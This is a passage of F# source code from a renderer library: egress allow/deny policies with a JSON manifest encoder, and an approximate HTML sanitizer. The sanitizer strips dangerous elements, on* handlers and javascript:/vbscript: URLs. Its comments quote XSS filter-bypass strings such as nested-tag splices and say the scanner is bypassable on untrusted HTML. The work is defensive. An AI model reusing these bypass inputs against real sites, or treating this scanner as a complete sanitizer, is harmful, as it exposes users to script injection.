        | EgressVerdict.Allowed emitted -> Some emitted, []
        | refused ->
            None,
            (match egressRefusalMarker refused with
             | Some kv -> [ kv ]
             | None -> [])

// ─── Shipped policies ──────────────────────────────────────────────────────

/// Deny every destination that leaves the origin.
///
/// THE DEFAULT FOR A DECODED (WIRE) TREE. An emission cannot declare its own
/// egress, so absent a host's declaration it gets none — the same
/// default-deny-then-reach-for-permissive-by-name inversion the dispatch gate
/// and the effect registry already take.
let denyNonLocalEgress: EgressPolicy =
    { Rules = []
      AllowAnyOrigin = false
      AllowLocal = true
      AllowNonNetwork = false }

/// Permit every destination.
///
/// The posture for a HAND-AUTHORED tree, where the author is the trust
/// boundary. Named rather than default so reaching it is a deliberate,
/// greppable act — the pattern every other gate inversion in this codebase
/// follows.
let permissiveEgress: EgressPolicy =
    { Rules = []
      AllowAnyOrigin = true
      AllowLocal = true
      AllowNonNetwork = true }

/// Declare an origin for a set of classes. An empty class list is taken as
/// EVERY class — the ergonomic reading of "allow this origin", distinct from
/// an `EgressRule` whose `Classes` is empty, which permits nothing. The two
/// readings are deliberately split across the constructor and the record: the
/// record is data and says exactly what it lists; the helper is a convenience
/// and says what a caller writing one line means.
let allowOrigin (origin: EgressOrigin) (classes: EgressClass list) (policy: EgressPolicy) : EgressPolicy =
    let classes = if List.isEmpty classes then EgressClass.all else classes

    { policy with
        Rules = policy.Rules @ [ { Origin = origin; Classes = classes } ] }

/// Whether a policy permits anything beyond its own origin. Cheap answer to the
/// question a manifest reader asks first.
let hasNonLocalEgress (policy: EgressPolicy) : bool =
    policy.AllowAnyOrigin
    || policy.AllowNonNetwork
    || policy.Rules |> List.exists (fun r -> not (List.isEmpty r.Classes))

// ─── Manifest projection ───────────────────────────────────────────────────

let private jsonEscape (s: string) : string =
    let sb = System.Text.StringBuilder(s.Length + 2)

    for ch in s do
        match ch with
        | '"' -> sb.Append "\\\"" |> ignore
        | '\\' -> sb.Append "\\\\" |> ignore
        | '\n' -> sb.Append "\\n" |> ignore
        | '\r' -> sb.Append "\\r" |> ignore
        | '\t' -> sb.Append "\\t" |> ignore
        | c when int c < 0x20 -> sb.Append("\\u").Append((int c).ToString("x4")) |> ignore
        | c -> sb.Append c |> ignore

    sb.ToString()

let private jsonString (s: string) : string = "\"" + jsonEscape s + "\""

/// Canonical, deterministic JSON projection of a policy — the field a
/// composition manifest carries so declared egress is reviewable and diffable
/// beside everything else the composition may do.
///
/// Deterministic by sorting: rules by `(match, origin)` and classes by their
/// wire order, so two runs over the same policy produce the same bytes and a
/// manifest diff shows a policy change rather than a list reshuffle.
///
/// **Encode only, and that is the design rather than an omission.** There is no
/// decoder here and there must not be one on this seam: a policy that can
/// arrive as data is a policy a hostile emission can widen, and an allowlist
/// that its own subject can edit is not an allowlist. A policy is constructed
/// by the HOST, in host code. This projection exists so a reviewer can read
/// what the host declared — not so a tree can declare it.
let encodeEgressPolicy (policy: EgressPolicy) : string =
    let ruleJson (r: EgressRule) =
        let matchKind, origin =
            match r.Origin with
            | ExactHost h -> "exact", normalizeHost h
            | HostSuffix s -> "suffix", normalizeHost s

        let classes =
            EgressClass.all
            |> List.filter (fun c -> List.contains c r.Classes)
            |> List.map (EgressClass.name >> jsonString)
            |> String.concat ","

        (matchKind, origin),
        sprintf "{\"classes\":[%s],\"match\":%s,\"origin\":%s}" classes (jsonString matchKind) (jsonString origin)

    let rules =
        policy.Rules
        |> List.map ruleJson
        |> List.sortBy fst
        |> List.map snd
        |> String.concat ","

    sprintf
        "{\"allowAnyOrigin\":%b,\"allowLocal\":%b,\"allowNonNetwork\":%b,\"rules\":[%s]}"
        policy.AllowAnyOrigin
        policy.AllowLocal
        policy.AllowNonNetwork
        rules

// ─── Markdown raw-HTML sanitization ────────────────────────────────────────

/// ASCII case fold of ONE UTF-16 unit: `A`-`Z` to `a`-`z`, everything else unchanged.
///
/// Deliberately not a lowered copy of the string (Phase 2010, the renderer's port of
/// fuaran-core#291). Under Fable a string lowercase is `toLowerCase()`, which is not
/// length-preserving — U+0130 becomes two units — so an index taken from a lowered copy and applied
/// to the original lands on the wrong characters, one position per such character: the sweep then
/// rewrites the wrong text, and on a long enough run it throws. Every token the sweep scans for (an
/// element name, `on`, a URL scheme) is ASCII and a browser compares each of them ASCII
/// case-insensitively, so the per-unit fold is the whole of what a scan needs, and it is the same
/// function on both pipelines: no index ever comes from a string of another length.
let private foldAscii (c: char) : char =
    if c >= 'A' && c <= 'Z' then char (int c + 32) else c

/// The first index at or after `start` where `needle` occurs in `hay`, comparing each unit of `hay`
/// through `foldAscii`, or `-1`. `needle` MUST already be lower-case ASCII (every caller passes a
/// literal). The index is into `hay` itself. `String.IndexOf` with `OrdinalIgnoreCase` is not used
/// for the same reason a lowered copy is not: under Fable it lowers both strings.
///
/// Only a place that holds the needle's first letter, in either case, is compared unit by unit:
/// the platform finds those far faster than a loop over every unit does, and this runs over the
/// whole of a drawing on every step of a turn (Phase 3131).
let private indexOfFolded (hay: string) (needle: string) (start: int) : int =
    let last = hay.Length - needle.Length
    let lower = needle[0]

    let upper =
        if lower >= 'a' && lower <= 'z' then
            char (int lower - 32)
        else
            lower

    let next (c: char) (from: int) =
        if from > last then
            System.Int32.MaxValue
        else
            match hay.IndexOf(c, from) with
            | -1 -> System.Int32.MaxValue
            | at -> at

    let start = max 0 start
    let mutable lowerAt = next lower start

    let mutable upperAt =
        if upper = lower then
            System.Int32.MaxValue
        else
            next upper start

    let mutable found = -1

    while found < 0 && min lowerAt upperAt <= last do
        let i = min lowerAt upperAt
        let mutable k = 1

        while k < needle.Length && foldAscii hay[i + k] = needle[k] do
            k <- k + 1

        if k = needle.Length then found <- i
        elif i = lowerAt then lowerAt <- next lower (i + 1)
        else upperAt <- next upper (i + 1)

    found

let private isAsciiLetter (c: char) =
    (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')

let private isHtmlSpace (c: char) =
    c = ' ' || c = '\t' || c = '\n' || c = '\r' || c = '\f'

/// An attribute name the handler strip removes: `on` under the ASCII fold, then at least one more
/// unit. That class is wider than the event-handler set, never narrower.
let private isHandlerName (name: string) =
    name.Length > 2 && foldAscii name[0] = 'o' && foldAscii name[1] = 'n'

/// One tag starting at `lt` (its name at `nameAt`), minus its handler attributes, and the index the
/// caller resumes from: just past the closing `>`, the end of input, or the `<` at which a quoted
/// value was abandoned.
let private scanTag (s: string) (lt: int) (nameAt: int) : string * int =
    let n = s.Length
    let mutable i = nameAt

    while i < n && not (isHtmlSpace s[i]) && s[i] <> '/' && s[i] <> '>' do
        i <- i + 1

    let mutable out = s.Substring(lt, i - lt)
    // Separators seen since the last emitted attribute. When an attribute is dropped, the separator
    // before it goes with it, and the next kept attribute is given one space if it would otherwise
    // touch what precedes it.
    let mutable pending = ""
    let mutable needSeparator = false
    let mutable resumeAt = -1

    while resumeAt < 0 && i < n do
        let c = s[i]

        if isHtmlSpace c || c = '/' then
            pending <- pending + string c
            i <- i + 1
        elif c = '>' then
            out <- out + pending + ">"
            pending <- ""
            resumeAt <- i + 1
        else
            let start = i
            i <- i + 1 // the first name unit, which may be `=`

            while i < n && not (isHtmlSpace s[i]) && s[i] <> '/' && s[i] <> '>' && s[i] <> '=' do
                i <- i + 1

            let name = s.Substring(start, i - start)
            let mutable k = i

            while k < n && isHtmlSpace s[k] do
                k <- k + 1

            let mutable abandonedAt = -1

            if k < n && s[k] = '=' then
                k <- k + 1

                while k < n && isHtmlSpace s[k] do
                    k <- k + 1

                if k < n && (s[k] = '"' || s[k] = '\'') then
                    let close = s.IndexOf(s[k], k + 1)
                    let lt2 = s.IndexOf('<', k + 1)

                    if lt2 >= 0 && (close < 0 || lt2 < close) then
                        i <- lt2
                        abandonedAt <- lt2
                    else
                        i <- if close < 0 then n else close + 1
                else
                    while k < n && not (isHtmlSpace s[k]) && s[k] <> '>' do
                        k <- k + 1

                    i <- k

            if isHandlerName name then
                if pending <> "" then
                    needSeparator <- true
            else
                let sep = if pending = "" && needSeparator then " " else pending
                out <- out + sep + s.Substring(start, i - start)
                needSeparator <- false

            pending <- ""

            if abandonedAt >= 0 then
                resumeAt <- abandonedAt

    if resumeAt < 0 then
        out <- out + pending
        resumeAt <- n

    out, resumeAt

/// Strip inline `on*` event-handler attributes, by reading attribute NAMES (Phase 2804; the
/// TypeScript renderer's `stripEventHandlers` is the same scan, and the two must agree byte for
/// byte, since the client hydrates what the server rendered).
///
/// The previous sweep matched any white-space-led `on<letter>` run inside a `<...>` interior,
/// attribute values included, so a chart whose series was named "online" lost the word (and the
/// value's closing quote) from its SVG `aria-label`: ` online"` read as a boolean attribute. This
/// pass tokenizes each tag the way the HTML tokenizer does and decides on the attribute name alone.
///
///  - A tag opens only at `<` followed by an ASCII letter (or `</` and a letter), which is where the
///    HTML tokenizer opens one. Any other `<` is text, as it is to the browser, and text is never
///    rewritten.
///  - Inside a tag, attributes are separated by white space and `/`, a name runs to white space,
///    `/`, `>` or `=` (a leading `=` belongs to the name), and a value is double-quoted,
///    single-quoted or unquoted. A quoted value may be followed directly by the next attribute.
///  - An attribute whose name begins with `on` (ASCII case-insensitive) and is longer than `on` is
///    removed together with its value.
///  - A quoted value that reaches a `<` before its closing quote is NOT trusted to be a value. The
///    scan ends the attribute there and reads on from the `<` as markup, so a context this scan does
///    not model (a comment, raw text, a stray quote) can make it strip more than a browser would,
///    never less.
///
/// Everything else, separators included, is copied unit for unit.
///
/// The output is gathered in a builder. Appending to a string once per tag copies everything
/// written so far each time, which made the pass quadratic in the document: a 600 KB markdown
/// document with 24,000 tags took over twenty seconds here (found 2026-12-07).
let private stripEventHandlers (s: string) : string =
    let n = s.Length
    let out = System.Text.StringBuilder(n)
    let mutable i = 0

    while i < n do
        let lt = s.IndexOf('<', i)

        if lt < 0 then
            out.Append(s.Substring(i)) |> ignore
            i <- n
        else
            let nameAt = if lt + 1 < n && s[lt + 1] = '/' then lt + 2 else lt + 1

            if nameAt >= n || not (isAsciiLetter s[nameAt]) then
                out.Append(s.Substring(i, lt + 1 - i)) |> ignore
                i <- lt + 1
            else
                let tag, resume = scanTag s lt nameAt
                out.Append(s.Substring(i, lt - i)).Append(tag) |> ignore
                i <- resume

    out.ToString()

/// One pass of the sweep `sanitizeMarkdownHtml` repeats to a fixed point; its contract is
/// documented there.
let private scrubPass (html: string) : string =
    if isNull html || html = "" then
        ""
    else
        let mutable result = html

        // Remove balanced dangerous element blocks. Iterates so nested /
        // sibling occurrences are all caught.
        let dangerousElements =
            [ "script"; "iframe"; "object"; "embed"; "form"; "link"; "meta" ]

        // An HTML tag name ends at whitespace, `/` or `>`, so a match on the bare
        // prefix is a match on a DIFFERENT element: `<metadata>` is not `<meta>`,
        // and `<linearGradient>` is not `<link>`. Both are real SVG elements the
        // drawing builder emits, and before Phase 1546 the first of them lost its
        // opening tag to this sweep, leaving the provenance document's text loose
        // in the figure. Requiring the boundary narrows only false positives: no
        // spelling of a real `<meta>` element survives it, because the name has to
        // be delimited for a parser to read it as that element in the first place.
        // End of input counts as a boundary, so a truncated `…<script` is still
        // stripped.
        let isTagNameBoundary (s: string) (index: int) =
            index >= s.Length
            || (let c = s[index] in c = ' ' || c = '\t' || c = '\n' || c = '\r' || c = '/' || c = '>')

        let indexOfElementOpen (s: string) (openTag: string) =
            let mutable from = 0
            let mutable found = -1

            while found < 0 && from <= s.Length - openTag.Length do
                let i = indexOfFolded s openTag from

                if i < 0 then
                    from <- s.Length
                elif isTagNameBoundary s (i + openTag.Length) then
                    found <- i
                else
                    from <- i + 1

            found

        for tag in dangerousElements do
            let openTag = "<" + tag
            let closeTag = "</" + tag + ">"

            let mutable keepGoing = true

            while keepGoing do
                let i = indexOfElementOpen result openTag

                if i < 0 then
                    keepGoing <- false
                else
                    let j = indexOfFolded result closeTag i

                    if j >= 0 then
                        result <- result.Remove(i, j + closeTag.Length - i)
                    else
                        // Unbalanced open tag — strip from the open `<` to
                        // the next `>` so we don't leave a half-tag.
                        let endBracket = result.IndexOf('>', i)

                        if endBracket >= 0 then
                            result <- result.Remove(i, endBracket - i + 1)
                        else
                            // No closing `>` at all — drop the tail.
                            result <- result.Substring(0, i)

                            keepGoing <- false

        result <- stripEventHandlers result

        // Strip `javascript:` / `vbscript:` URLs — TAG-INTERIOR ANCHORED, so
        // that text is never rewritten, the discipline `stripEventHandlers`
        // also keeps (Phase 1523).
        //
        // Unanchored, this sweep rewrote VISIBLE PROSE. The markdown source
        // `Never write \`javascript:\` in an href` renders to a `<code>` element
        // whose TEXT is the literal token, and the scan replaced it with
        // `about:blank` — so a document explaining the hazard could not state
        // it, and the reader was shown a sentence the author never wrote. The
        // same applies to any body text mentioning the scheme: a security
        // changelog, a code sample, a refusal message quoted back to a user.
        //
        // A real `javascript:` URL can only do harm as the VALUE of an
        // attribute — `href`, `src`, `action`, `formaction`, `xlink:href`,
        // `data`, `poster`. Every one of those sits inside a `<…>` tag, so
        // restricting the scan to tag interiors is not a heuristic narrowing:
        // it is the precise set of positions where the token is a URL rather
        // than a word. Outside a tag the token is text, and the markdown
        // renderer has already escaped that text by construction — which is
        // what makes leaving it alone safe as well as correct.
        //
        // The interior test is a single pass: `<` opens an interior, `>`
        // closes it (`stripEventHandlers` tokenizes tags instead, Phase 2804). That is approximate on
        // arbitrary HTML (a `>` inside a quoted attribute value ends the
        // interior early) and sound on this function's documented input, the
        // deterministic GFM renderer's output. Erring early ends the interior
        // and therefore SKIPS a rewrite — the direction of error that leaves
        // prose intact — which is why the precondition note above matters as
        // much as it does.
        let dangerousProtocols = [ "javascript:"; "vbscript:" ]

        for proto in dangerousProtocols do
            let mutable keepGoing = true
            let mutable searchFrom = 0

            while keepGoing do
                let i = indexOfFolded result proto searchFrom

                if i < 0 then
                    keepGoing <- false
                else
                    // Is index `i` inside a tag? Scan back for the nearest `<`
                    // or `>`: a `<` means the interior is open here, a `>` (or
                    // the start of the document) means it is not.
                    let mutable j = i - 1
                    let mutable insideTag = false
                    let mutable settled = false

                    while j >= 0 && not settled do
                        if result[j] = '<' then
                            insideTag <- true
                            settled <- true
                        elif result[j] = '>' then
                            settled <- true
                        else
                            j <- j - 1

                    if insideTag then
                        // Replace with `about:blank` so the surrounding
                        // attribute remains structurally valid.
                        result <- result.Substring(0, i) + "about:blank" + result.Substring(i + proto.Length)
                        searchFrom <- i + "about:blank".Length
                    else
                        // Body text. Leave it exactly as the author wrote it and
                        // resume the scan past this occurrence — advancing is
                        // what keeps the loop terminating now that a match no
                        // longer always shortens the string.
                        searchFrom <- i + proto.Length

        result

/// Strip `<script>` / `<iframe>` / `<object>` / `<embed>` / `<link>` /
/// `<meta>` / `<form>` elements (open tags + balanced bodies) from a
/// chunk of HTML, plus inline `on*=` event-handler attributes, plus
/// `javascript:` / `vbscript:` href / src values. Approximate: this is
/// NOT a full HTML parser, but since Phase 292 the Fuaran render path feeds
/// it the deterministic GFM renderer's output (a known, escaped-by-
/// construction shape), so the substring sweep is sufficient defence in
/// depth on top of that renderer's own escaping.
///
/// Hosts that need full DOMPurify-level sanitization layer it consumer-
/// side over the markdown emission — Fuaran's renderer-side pass is the
/// floor, not the ceiling. The contract is documented in
/// `fuaran-dotnet/SANITIZATION.md`.
///
/// ⚠️ PRECONDITION (Phase 303): this is a *defence-in-depth* sweep over the Fuaran GFM renderer's
/// own already-escaped-by-construction output — NOT a general-purpose HTML sanitizer. It is an
/// approximate scanner with the usual gaps (its tag tokenizer models no comment, raw-text or entity
/// context, and its scheme sweep matches substrings), sound for the renderer's narrow output shape but
/// bypassable on arbitrary untrusted HTML. Do NOT call it as the sole sanitizer for HTML from an
/// untrusted source — route such input through a real sanitizer (DOMPurify-class) first.
///
/// **The sweep repeats until it changes nothing** (Phase 2010; Core adopted the same rule in its
/// Phase 349). One pass is not enough: REMOVING text splices its neighbours together, and the splice
/// can form something an EARLIER step of the same pass already swept — `<scr<iframe>ipt>` loses its
/// `<iframe>` after the `<script` step has run and came out a live `<script>` (stripping the handler
/// from `<scri onx=""pt>` did the same until Phase 2804, whose strip keeps a separator). At the fixed point no step finds anything, which is
/// exactly the floor this function claims, and the output is idempotent by construction.
///
/// It terminates. Count the text's length plus two per `javascript:` / `vbscript:` occurrence in it.
/// A scheme rewrite leaves that count unchanged or lowers it (the occurrence goes and `about:blank`,
/// which can form neither scheme, is at most two units longer). Every removal lowers it by at least
/// one: it takes at least three units net (a handler's name is `on` and at least one more unit, and
/// the one space the strip may give back stands for a separator it took; an element's shortest
/// opener is longer) and can form at most one new scheme at its splice point, because
/// neither scheme can overlap another occurrence. And after the first pass a pass that removes
/// nothing changes nothing: the scheme step ends every pass with no scheme left inside a tag, so a
/// pass can only find a new one where a removal moved a tag boundary. So every pass after the first
/// that changes the text lowers a non-negative count.
let sanitizeMarkdownHtml (html: string) : string =
    if isNull html then
        ""
    else
        let mutable current = scrubPass html
        let mutable next = scrubPass current

        while next <> current do
            current <- next
            next <- scrubPass current

        current

/// Defence-in-depth sanitizer for `Embed.SrcDoc` inline HTML (Phase 3179, D80).
/// Runs the fixed-point HTML scrub pass (`sanitizeMarkdownHtml`) before binding
/// `srcdoc` inside a strictly `sandbox=""` iframe.
let sanitizeEmbedSrcDoc (html: string) : string = sanitizeMarkdownHtml html
